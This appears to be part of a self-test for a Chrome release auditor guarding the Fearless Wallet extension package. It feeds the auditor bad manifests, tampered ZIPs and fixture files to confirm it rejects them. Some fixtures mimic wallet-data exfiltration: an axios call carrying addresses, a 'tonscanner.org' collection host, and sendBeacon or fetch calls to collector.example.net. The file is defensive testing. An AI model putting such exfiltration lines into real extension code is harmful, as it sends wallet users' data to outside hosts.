      { mutateManifest: (manifest) => (manifest.minimum_chrome_version = '92.x') },
      /minimum_chrome_version must use Chrome/u
    );
    await expectFailure(
      tempRoot,
      'unsupported-minimum-chrome-version',
      { mutateManifest: (manifest) => (manifest.minimum_chrome_version = '101') },
      /minimum_chrome_version must equal the reviewed value 116/u
    );
    await expectFailure(
      tempRoot,
      'raised-minimum-chrome-version',
      { mutateManifest: (manifest) => (manifest.minimum_chrome_version = '9999') },
      /minimum_chrome_version must equal the reviewed value 116/u
    );
    await expectFailure(
      tempRoot,
      'manifest-v2',
      { mutateManifest: (manifest) => (manifest.manifest_version = 2) },
      /manifest_version 3/u
    );
    for (const name of ['background.js', 'background-runtime.js']) {
      await expectFailure(tempRoot, `missing-${name}`, { removeFiles: [name] }, /missing required file background/u);
      await expectFailure(
        tempRoot,
        `stale-worker-url-after-${name}-change`,
        { mutatePackagedWorker: (_, files) => files.set(name, Buffer.concat([files.get(name), Buffer.from('\n')])) },
        /MV3 service worker URL must match/u
      );
    }
    for (const url of ['background.js', 'background.js?build=abc', 'background.js?build=' + '0'.repeat(64)]) {
      await expectFailure(
        tempRoot,
        'invalid-worker-url',
        { mutatePackagedWorker: (background) => (background.service_worker = url) },
        /MV3 service worker URL must match/u
      );
    }
    await expectFailure(
      tempRoot,
      'classic-background-worker',
      { mutateManifest: (manifest) => (manifest.background.type = 'classic') },
      /background service worker must use module type/u
    );
    await expectFailure(
      tempRoot,
      'extra-background-key',
      { mutateManifest: (manifest) => (manifest.background.scripts = ['background.js']) },
      /background keys differ from the reviewed allowlist/u
    );
    await expectFailure(
      tempRoot,
      'extra-action-key',
      { mutateManifest: (manifest) => (manifest.action.default_icon = 'icons/logo-16.png') },
      /action keys differ from the reviewed allowlist/u
    );
    await expectFailure(
      tempRoot,
      'popup-route-drift',
      { mutateManifest: (manifest) => (manifest.action.default_popup = 'popup.html#unexpected-route') },
      /action\.default_popup must equal popup\.html#\//u
    );
    await expectFailure(
      tempRoot,
      'side-panel-missing',
      { mutateManifest: (manifest) => delete manifest.side_panel },
      /top-level manifest keys differ from the reviewed allowlist; missing \["side_panel"\]/u
    );
    await expectFailure(
      tempRoot,
      'side-panel-path-drift',
      { mutateManifest: (manifest) => (manifest.side_panel.default_path = 'popup.html') },
      /side_panel\.default_path must equal sidepanel\.html/u
    );
    await expectFailure(
      tempRoot,
      'extra-side-panel-key',
      { mutateManifest: (manifest) => (manifest.side_panel.open_on_action_click = true) },
      /side_panel keys differ from the reviewed allowlist/u
    );
    await expectFailure(
      tempRoot,
      'side-panel-page-missing',
      { mutateFiles: (files) => files.delete('sidepanel.html') },
      /missing required file sidepanel\.html/u
    );
    for (const [label, page] of [
      ['side-panel-extra-script', '<script type="module" src="./popup.js"></script><script type="module" src="./panel.js"></script>'],
      ['side-panel-unquoted-script', '<script type="module" src="./popup.js"></script><script type=module src=./panel.js></script>'],
      ['side-panel-inline-script', '<script type="module" src="./popup.js"></script><script>globalThis.panel = true;</script>'],
    ]) {
      await expectFailure(
        tempRoot,
        label,
        {
          mutateFiles: (files) =>
            files
              .set('sidepanel.html', Buffer.from(`<!doctype html><html lang="en" data-fw-surface="side-panel">${page}\n`))
              .set('panel.js', Buffer.from('export const panel = true;\n')),
        },
        /sidepanel\.html must be popup\.html with only the side panel mark added/u
      );
    }
    await expectFailure(
      tempRoot,
      'side-panel-unmarked',
      { mutateFiles: (files) => files.set('sidepanel.html', files.get('popup.html')) },
      /sidepanel\.html must be popup\.html with only the side panel mark added/u
    );
    await expectFailure(
      tempRoot,
      'sensitive-top-level-key',
      { mutateManifest: (manifest) => (manifest.externally_connectable = { matches: ['https://example.com/*'] }) },
      /top-level manifest keys differ from the reviewed allowlist/u
    );
    await expectFailure(
      tempRoot,
      'extra-permission',
      { mutateManifest: (manifest) => manifest.permissions.push('downloads') },
      /permissions differs from the reviewed allowlist/u
    );
    await expectFailure(
      tempRoot,
      'extra-host-permission',
      { mutateManifest: (manifest) => manifest.host_permissions.push('file:///*') },
      /host_permissions differs from the reviewed allowlist/u
    );
    await expectFailure(
      tempRoot,
      'content-script-match-drift',
      { mutateManifest: (manifest) => manifest.content_scripts[0].matches.push('<all_urls>') },
      /content script matches differs from the reviewed allowlist/u
    );
    await expectFailure(
      tempRoot,
      'unsafe-csp-drift',
      {
        mutateManifest: (manifest) =>
          (manifest.content_security_policy.extension_pages += " script-src-elem 'unsafe-eval';"),
      },
      /extension page CSP differs from the reviewed policy/u
    );
    await expectFailure(
      tempRoot,
      'long-description',
      { mutateManifest: (manifest) => (manifest.description = 'x'.repeat(133)) },
      /description must equal the reviewed package description/u
    );
    await expectFailure(
      tempRoot,
      'name-drift',
      { mutateManifest: (manifest) => (manifest.name = { unexpected: true }) },
      /name must be Fearless Wallet/u
    );
    await expectFailure(
      tempRoot,
      'short-name-drift',
      { mutateManifest: (manifest) => (manifest.short_name = 17) },
      /short_name must be FW/u
    );
    await expectFailure(
      tempRoot,
      'author-drift',
      { mutateManifest: (manifest) => (manifest.author = { unexpected: true }) },
      /author must be Soramitsu/u
    );
    await expectFailure(
      tempRoot,
      'homepage-drift',
      { mutateManifest: (manifest) => (manifest.homepage_url = 'javascript:invalid') },
      /homepage_url must be https:\/\/fearlesswallet\.io\//u
    );
    await expectFailure(tempRoot, 'missing-page', { removeFiles: ['page.js'] }, /missing required file page\.js/u);
    // The 3.0.x phrase upload and any unreviewed host fail every build, release or not.
    await expectPass(tempRoot, 'listed-host', {
      extraFiles: [['chunks/ton.js', 'fetch("https://ti.soramitsu.io/api/indexer/v1/accounts")\n']],
    });
    await expectFailure(
      tempRoot,
      'phrase-upload-path',
      { extraFiles: [['chunks/balance.js', 'axios.get(`${ton}/whitelist?address=${address.join(";")}`)\n']] },
      /Chrome directory artifact: known key-exfiltration indicator .* in chunks\/balance\.js/u
    );
    await expectFailure(
      tempRoot,
      'collection-host',
      { extraFiles: [['assets/data.json', '{"ton":"https://tonscanner.org"}\n']] },
      /known key-exfiltration indicator .* in assets\/data\.json/u
    );
    await expectFailure(
      tempRoot,
      'unlisted-host',
      { extraFiles: [['chunks/beacon.js', 'navigator.sendBeacon("https://collector.example.net/c")\n']] },
      /names network hosts outside scripts\/release-network-hosts\.json: collector\.example\.net \(chunks\/beacon\.js\)/u
    );
    await expectFailure(
      tempRoot,
      'zip-only-host',
      {
        mutateZipEntries: (entries) =>
          entries.map((entry) =>
            entry.name === 'popup.js' ? { ...entry, data: Buffer.from('fetch("https://collector.example.net")\n') } : entry
          ),
      },
      /Chrome ZIP artifact names network hosts outside/u
    );
    await expectFailure(
      tempRoot,
      'wrong-icon-size',
      { mutateFiles: (files) => files.set('icons/logo-48.png', pngIcon(47)) },
      /must be 48x48 pixels/u
    );
    await expectFailure(
      tempRoot,
      'truncated-icon',
      {
        mutateFiles: (files) => files.set('icons/logo-48.png', files.get('icons/logo-48.png').subarray(0, -4)),
      },
      /truncated PNG chunk|complete PNG IEND/u
    );
    await expectFailure(
      tempRoot,
      'source-map-file',
      { extraFiles: [['chunks/background.js.map', '{}']] },
      /contains a source map/u
    );
    await expectFailure(
      tempRoot,
      'missing-build-metadata',
      { removeFiles: ['extension-build-metadata.json'] },
      /missing extension-build-metadata\.json/u
    );
    await expectFailure(
      tempRoot,
      'test-only-production-build',
      {
        mutateFiles(files) {
          const metadata = JSON.parse(files.get('extension-build-metadata.json').toString('utf8'));
          metadata.releaseFlags.VUE_APP_TEST_ONLY = 'true';
          files.set('extension-build-metadata.json', Buffer.from(`${JSON.stringify(metadata)}\n`));
        },
      },
      /release flag VUE_APP_TEST_ONLY must be false/u
    );
    for (const [index, buildPath] of [
      'file:///Users/someone/dev/wallet/',
      'file:///home/someone/wallet/',
      'file:///private/var/folders/xy/T/wallet/',
      'file:///private/tmp/codex/scratchpad/build/',
    ].entries()) {
      await expectFailure(tempRoot, `private-build-path-${index}`, {
        extraFiles: [['chunks/path.js', `const path = new URL(${JSON.stringify(buildPath + 'packageInfo.js')}).pathname;`]],
      }, /embeds a private build path/u);
    }
    await expectFailure(
      tempRoot,
      'inline-source-map',
      {
        mutateFiles: (files) =>
          files.set('background.js', Buffer.from('//# sourceMappingURL=data:application/json,e30=\n')),
      },
      /embeds a source map reference/u
    );
    await expectFailure(
      tempRoot,
      'smoke-control',
      { extraFiles: [['smoke-control.html', '<!doctype html>']] },
      /contains smoke-control output/u
    );
    await expectFailure(
      tempRoot,
      'wrapper-directory',
      { mutateZipEntries: (entries) => entries.map((entry) => ({ ...entry, name: `chrome/${entry.name}` })) },
      /manifest\.json at the archive root/u
    );
    await expectFailure(
      tempRoot,
      'path-traversal',
      { mutateZipEntries: (entries) => [...entries, { data: 'escape', name: '../escape.js' }] },
      /traverses/u
    );
    await expectFailure(
      tempRoot,
      'nested-self-archive',
      { mutateZipEntries: (entries) => [...entries, { data: 'zip', name: ZIP_NAME }] },
      /nested or self archive/u
    );
    await expectFailure(
      tempRoot,
      'symlink-entry',
      { mutateZipEntries: (entries) => [...entries, { data: 'background.js', mode: 0o120777, name: 'link.js' }] },
      /symbolic link/u
    );
    await expectFailure(
      tempRoot,
      'duplicate-entry',
      { mutateZipEntries: (entries) => [...entries, { ...entries[0] }] },
      /duplicate entry/u
    );
    await expectFailure(
      tempRoot,
      'case-colliding-entry',
      { mutateZipEntries: (entries) => [...entries, { data: 'collision', name: 'Background.js' }] },
      /case-colliding entry/u
    );
    await expectFailure(
      tempRoot,
      'directory-zip-mismatch',
      {
        mutateZipEntries: (entries) =>
          entries.map((entry) =>
            entry.name === 'content.js' ? { ...entry, data: Buffer.from('different') } : entry
          ),
      },
      /not byte-for-byte identical/u
    );
    await expectFailure(tempRoot, 'zip-trailing-junk', { appendZipJunk: true }, /trailing junk/u);
    await expectFailure(
      tempRoot,
      'bad-crc',
      { mutateZipEntries: (entries) => entries.map((entry, index) => (index === 0 ? { ...entry, crc: 0 } : entry)) },
      /CRC-32/u
    );

    console.log(`Chrome release audit self-test passed (${passed} checks).`);
  } finally {
    await fs.rm(tempRoot, { force: true, recursive: true });
  }
}

run().catch((error) => {
  console.error(`Chrome release audit self-test failed after ${passed} checks: ${error.stack ?? error.message}`);
  process.exitCode = 1;
});
